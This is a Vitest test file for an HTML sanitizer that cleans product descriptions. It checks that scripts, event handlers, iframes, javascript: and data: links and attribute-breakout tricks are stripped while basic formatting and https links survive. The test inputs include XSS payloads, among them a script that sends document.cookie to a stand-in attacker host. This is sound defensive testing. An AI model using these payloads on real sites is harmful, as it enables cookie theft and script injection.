import { describe, expect, it } from "vitest";
import { sanitizeHtml } from "../src/render/sanitize-html";

describe("sanitizeHtml", () => {
  it("keeps the simple formatting real descriptions use", () => {
    const html =
      "<p>Our loudest roast.</p><ul><li>Tastes like <strong>dark</strong> chocolate &amp; jaggery</li><li><em>Brews</em> well</li></ul><h3>Care</h3><p>Hand wash<br>Dry flat</p>";
    expect(sanitizeHtml(html)).toBe(html);
  });

  it("removes a malicious description: script, event handlers, img onerror, iframe", () => {
    const evil =
      '<p onclick="steal()">Hi<script>fetch("https://evil.example/?c="+document.cookie)</script>' +
      '<img src=x onerror=alert(1)><iframe src="https://evil.example"></iframe><svg onload=alert(1)><circle/></svg>there</p>';
    const out = sanitizeHtml(evil);
    expect(out).toBe("<p>Hithere</p>");
    expect(out).not.toMatch(/script|onerror|onclick|onload|iframe|svg|img|alert|cookie/i);
  });

  it("drops javascript:, data: and http links but keeps the text", () => {
    expect(sanitizeHtml('<a href="javascript:alert(1)">x</a>')).toBe("<a>x</a>");
    expect(sanitizeHtml('<a href=" JaVaScRiPt:alert(1)">x</a>')).toBe("<a>x</a>");
    expect(sanitizeHtml('<a href="&#106;avascript:alert(1)">x</a>')).toBe("<a>x</a>");
    expect(sanitizeHtml('<a href="data:text/html,<script>alert(1)</script>">x</a>')).toBe("<a>x</a>");
    expect(sanitizeHtml('<a href="http://example.com">x</a>')).toBe("<a>x</a>");
  });

  it("keeps https links, strips other attributes and adds rel", () => {
    expect(sanitizeHtml('<a href="https://example.com/care?a=1&amp;b=2" target="_blank" onclick="x()">Care</a>')).toBe(
      '<a href="https://example.com/care?a=1&amp;b=2" rel="noopener nofollow">Care</a>',
    );
  });

  it("cannot break out through quoted attributes", () => {
    const out = sanitizeHtml('<a title="x>y" href="https://e.com" onmouseover="alert(1)">z</a>');
    expect(out).toBe('<a href="https://e.com/" rel="noopener nofollow">z</a>');
    expect(sanitizeHtml('<p title="a"onmouseover="alert(1)">t</p>')).toBe("<p>t</p>");
  });

  it("drops comments, doctype and the content of style/script/template", () => {
    expect(sanitizeHtml("a<!-- <script>alert(1)</script> -->b")).toBe("ab");
    expect(sanitizeHtml("<!doctype html><style>body{display:none}</style>ok")).toBe("ok");
    expect(sanitizeHtml("<template><img src=x onerror=alert(1)></template>ok")).toBe("ok");
    expect(sanitizeHtml("<SCRIPT>alert(1)</SCRIPT>ok")).toBe("ok");
    expect(sanitizeHtml("<script>alert(1)")).toBe("");
  });

  it("escapes stray angle brackets and bare ampersands", () => {
    expect(sanitizeHtml("5 < 6 > 4 & more")).toBe("5 &lt; 6 &gt; 4 &amp; more");
    expect(sanitizeHtml("<p>open <a href=x")).toBe("<p>open &lt;a href=x</p>");
  });

  it("keeps text of unknown tags but not the tags", () => {
    expect(sanitizeHtml('<div class="x"><span style="color:red">Hi</span></div>')).toBe("Hi");
  });

  it("always returns balanced markup", () => {
    expect(sanitizeHtml("<p><strong>bold")).toBe("<p><strong>bold</strong></p>");
    expect(sanitizeHtml("</div></p>text<ul><li>a</ul>")).toBe("text<ul><li>a</li></ul>");
  });
});
